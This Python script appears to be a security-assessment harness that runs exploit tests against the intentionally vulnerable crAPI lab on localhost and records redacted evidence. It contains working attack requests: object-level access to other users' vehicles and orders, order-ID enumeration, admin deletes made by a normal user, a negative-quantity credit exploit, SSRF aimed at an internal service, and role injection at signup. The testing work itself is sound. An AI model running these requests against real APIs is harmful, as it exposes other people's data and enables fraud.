"""FinShield Phase 2: reproducible tests for the flagged candidates (C1-C9).

Runs only against crAPI on 127.0.0.1. Prints a VULN/OK/INCONCLUSIVE verdict per test
and writes redacted request/response evidence to evidence/phase2-evidence.md.
Some tests change lab state (place orders, delete a seeded video); each is labelled.
Re-run after Phase 4 fixes to get before/after evidence.

Usage: python scripts/phase2_tests.py
"""
import json
import pathlib
import re
import urllib.error
import urllib.request
from datetime import datetime, timezone

ROOT = pathlib.Path(__file__).resolve().parent.parent
ENV = ROOT / ".env"
EV = ROOT / "evidence" / "phase2-evidence.md"
BASE = "http://127.0.0.1:8888"
assert BASE.startswith("http://127.0.0.1"), "lab target must be loopback"

env = dict(l.split("=", 1) for l in ENV.read_text(encoding="utf-8").splitlines()
           if "=" in l and not l.lstrip().startswith("#"))
HIDE = [env.get("CRAPI_USER_A_PASSWORD", ""), env.get("CRAPI_USER_B_PASSWORD", "")]
log = []


def utc():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def redact(s):
    if not s:
        return s
    s = re.sub(r"eyJ[\w-]+\.[\w-]+\.[\w-]+", "<JWT>", s)
    for h in HIDE:
        if h:
            s = s.replace(h, "<PW>")
    return s


def call(method, path, body=None, token=None, raw=None):
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    req = urllib.request.Request(BASE + path, data=data, method=method,
                                 headers={"Content-Type": "application/json"})
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=25) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def ev(fid, label, method, path, status, resp, sent=None, verdict=""):
    body = f"\nRequest body: `{redact(json.dumps(sent))}`" if sent is not None else ""
    shown = redact(resp)
    shown = shown[:700] + " ...[truncated]" if len(shown) > 700 else shown
    log.append(f"### {fid} — {label}\n`{method} {path}` -> **{status}** {verdict}{body}\n\n```\n{shown}\n```\n")


def login(w):
    _, r = call("POST", "/identity/api/auth/login",
                {"email": env[f"CRAPI_USER_{w}_EMAIL"], "password": env[f"CRAPI_USER_{w}_PASSWORD"]})
    return json.loads(r)["token"]


def main():
    ta, tb = login("A"), login("B")
    va = json.loads(call("GET", "/identity/api/v2/vehicle/vehicles", token=ta)[1])[0]["uuid"]
    vb = json.loads(call("GET", "/identity/api/v2/vehicle/vehicles", token=tb)[1])[0]["uuid"]
    results = {}

    # F1 (C1) BOLA: A reads B's vehicle location
    st, r = call("GET", f"/identity/api/v2/vehicle/{vb}/location", token=ta)
    vuln = st == 200 and env["CRAPI_USER_B_EMAIL"] in r
    results["F1 BOLA vehicle location"] = vuln
    ev("F1", "A reads B's vehicle location by UUID (UUID leaked via community feed)",
       "GET", f"/identity/api/v2/vehicle/<B-uuid>/location", st, r, verdict="**VULN**" if vuln else "OK")

    # F2 (C9) BOLA: B places an order, A reads it and walks IDs
    _, r = call("POST", "/workshop/api/shop/orders", {"product_id": 1, "quantity": 1}, tb)
    oid = json.loads(r).get("id")
    st, r = call("GET", f"/workshop/api/shop/orders/{oid}", token=ta)
    vuln = st == 200 and env["CRAPI_USER_B_EMAIL"] in r
    walk = [call("GET", f"/workshop/api/shop/orders/{i}", token=ta)[0] for i in range(1, 6)]
    results["F2 BOLA orders"] = vuln
    ev("F2", f"A reads B's order #{oid}; then walks order IDs 1-5 -> {walk}",
       "GET", f"/workshop/api/shop/orders/{oid}", st, r, verdict="**VULN**" if vuln else "OK")

    # F3 (C5) BFLA + exposure: normal user lists all users
    st, r = call("GET", "/workshop/api/management/users/all", token=ta)
    vuln = st == 200 and r.count("@") > 1
    results["F3 BFLA management/users/all"] = vuln
    ev("F3", "Normal user lists all users' email + credit", "GET",
       "/workshop/api/management/users/all", st, r, verdict="**VULN**" if vuln else "OK")

    # F4 (C5) BFLA: normal user hits /admin/ delete (role not enforced)
    # find an existing video id by uploading one first for A, else probe id 2..4
    st = None
    for vid in (2, 3, 4, 5):
        s, r = call("DELETE", f"/identity/api/v2/admin/videos/{vid}", token=ta)
        if s in (200, 404):  # reached handler (not 401/403) => no role gate
            st, r, used = s, r, vid
            break
    vuln = st in (200, 404)  # a role gate would return 401/403 before the handler
    results["F4 BFLA admin videos delete"] = vuln
    ev("F4", f"Normal user calls admin delete (video id {used}); 200/404 = handler ran, no role gate",
       "DELETE", f"/identity/api/v2/admin/videos/{used}", st, r, verdict="**VULN**" if vuln else "OK")

    # F5 (C4) business logic: negative quantity mints credit
    before = json.loads(call("GET", "/workshop/api/shop/products", token=ta)[1]).get("credit")
    st, r = call("POST", "/workshop/api/shop/orders", {"product_id": 1, "quantity": -50}, ta)
    after = json.loads(call("GET", "/workshop/api/shop/products", token=ta)[1]).get("credit")
    vuln = after is not None and before is not None and after > before
    results["F5 negative-quantity credit mint"] = vuln
    ev("F5", f"Order quantity -50 of a $10 item; credit {before} -> {after}",
       "POST", "/workshop/api/shop/orders", st, r, sent={"product_id": 1, "quantity": -50},
       verdict="**VULN**" if vuln else "OK")

    # F6 (C3) excessive data exposure: pincode in vehicle object
    v = json.loads(call("GET", "/identity/api/v2/vehicle/vehicles", token=ta)[1])[0]
    vuln = v.get("pincode") is not None
    results["F6 excessive data exposure"] = vuln
    ev("F6", f"Vehicle object returns fields {sorted(v.keys())}; pincode present={vuln}",
       "GET", "/identity/api/v2/vehicle/vehicles", 200, json.dumps({k: v[k] for k in v if k != 'owner'}),
       verdict="**VULN**" if vuln else "OK")

    # F7 (C7) SSRF: contact_mechanic fetches attacker URL (internal, single, no amplification)
    internal = "http://mailhog:8025/api/v2/messages"
    body = {"mechanic_code": "TRAC_JHN", "problem_details": "finshield ssrf probe",
            "vin": "ABCDEF1234567890X", "mechanic_api": internal,
            "number_of_repeats": 1, "repeat_request_if_failed": False}
    st, r = call("POST", "/workshop/api/merchant/contact_mechanic", body, ta)
    vuln = st == 200 and "response_from_mechanic_api" in r
    results["F7 SSRF contact_mechanic"] = vuln
    ev("F7", "Server fetches attacker-controlled mechanic_api (internal-only service)",
       "POST", "/workshop/api/merchant/contact_mechanic", st, r, sent=body,
       verdict="**VULN**" if vuln else "OK")

    # F8 (C8) misconfig: JWT lifetime + inconsistent unauth errors
    import base64
    pl = json.loads(base64.urlsafe_b64decode(ta.split(".")[1] + "=="))
    hours = (pl["exp"] - pl["iat"]) / 3600
    errs = {p: call("GET", p)[0] for p in
            ("/identity/api/v2/user/dashboard", "/workshop/api/shop/products",
             "/community/api/v2/community/posts/recent")}
    results["F8 misconfig (JWT ttl / errors)"] = hours >= 24 or len(set(errs.values())) > 1
    ev("F8", f"JWT lifetime {hours:.0f}h; unauthenticated status codes vary: {errs}",
       "GET", "(various, no token)", "-", json.dumps(errs),
       verdict="**NOTE**")

    # C4a NEGATIVE control: mass assignment of role/credit at signup is ignored
    import random
    em = f"massctl{random.randint(1000,9999)}@finshield.test"
    pw = "Fs!Ctl9aXc12Z"
    call("POST", "/identity/api/auth/signup",
         {"name": "ctl", "email": em, "number": "9000008888", "password": pw,
          "role": "ROLE_ADMIN", "available_credit": 999999})
    tk = json.loads(call("POST", "/identity/api/auth/login", {"email": em, "password": pw})[1]).get("token")
    d = json.loads(call("GET", "/identity/api/v2/user/dashboard", token=tk)[1]) if tk else {}
    neg = d.get("role") == "ROLE_USER" and d.get("available_credit") == 100.0
    results["C4a signup mass-assignment (expected NOT vuln)"] = not neg  # True would be bad
    ev("C4a", f"Signup with role+credit injected; result role={d.get('role')} credit={d.get('available_credit')}",
       "POST", "/identity/api/auth/signup", 200,
       json.dumps({"role": d.get("role"), "available_credit": d.get("available_credit")}),
       verdict="OK (fields ignored)" if neg else "**VULN**")

    header = (f"# Phase 2 evidence (reproducible)\n\nGenerated {utc()} against {BASE}. "
              "Tokens and passwords redacted. VULN = confirmed; OK = not vulnerable; "
              "NOTE = misconfiguration observed.\n")
    EV.write_text(header + "\n" + "\n".join(log), encoding="utf-8")

    print(f"{'TEST':45} VERDICT")
    for k, v in results.items():
        mark = "VULN" if v else "ok"
        if k.startswith("C4a"):
            mark = "VULN (unexpected!)" if v else "ok (not vulnerable)"
        print(f"{k:45} {mark}")
    print("\nevidence ->", EV)


if __name__ == "__main__":
    main()
